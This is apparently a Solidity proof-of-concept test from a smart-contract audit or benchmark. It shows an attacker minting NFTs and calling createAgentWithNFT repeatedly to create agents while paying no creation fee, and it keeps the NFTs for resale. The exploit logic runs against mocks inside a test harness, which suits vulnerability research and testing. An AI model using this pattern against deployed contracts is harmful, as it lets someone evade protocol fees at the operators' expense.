// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L01_r4 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xA77AC4);
    uint256 constant K = 3;
    uint256 constant FEE = 100e18;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), FEE);
        for (uint256 i = 1; i <= K; i++) {
            nft.mint(attacker, i);
        }
    }

    function _attack() private {
        vm.startPrank(attacker);
        for (uint256 i = 1; i <= K; i++) {
            bytes32 pid = keccak256(abi.encodePacked("project", i));
            blueprint.createAgentWithNFT(pid, "proposal", address(0), "server", i);
        }
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        _attack();

        // Invariant under test: every created agent pays the configured creation fee.
        // Broken: attacker created K agents, protocol received zero fees (K * FEE unpaid).
        _impact("broken_invariant", 1);
        _impact("unpaid_fees", K * FEE);

        assertEq(blueprint.totalDeploymentRequest(), K, "agents not created");
        assertEq(mockToken.balanceOf(attacker), 0, "attacker paid nothing");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            0,
            "protocol collected no fee for K agents"
        );
        // NFTs are never escrowed/locked: attacker keeps them and can resell,
        // recovering the acquisition cost while retaining K agents.
        assertEq(nft.ownerOf(1), attacker, "NFT not still attacker-owned");
        assertEq(nft.ownerOf(K), attacker, "NFT not still attacker-owned");
    }
}
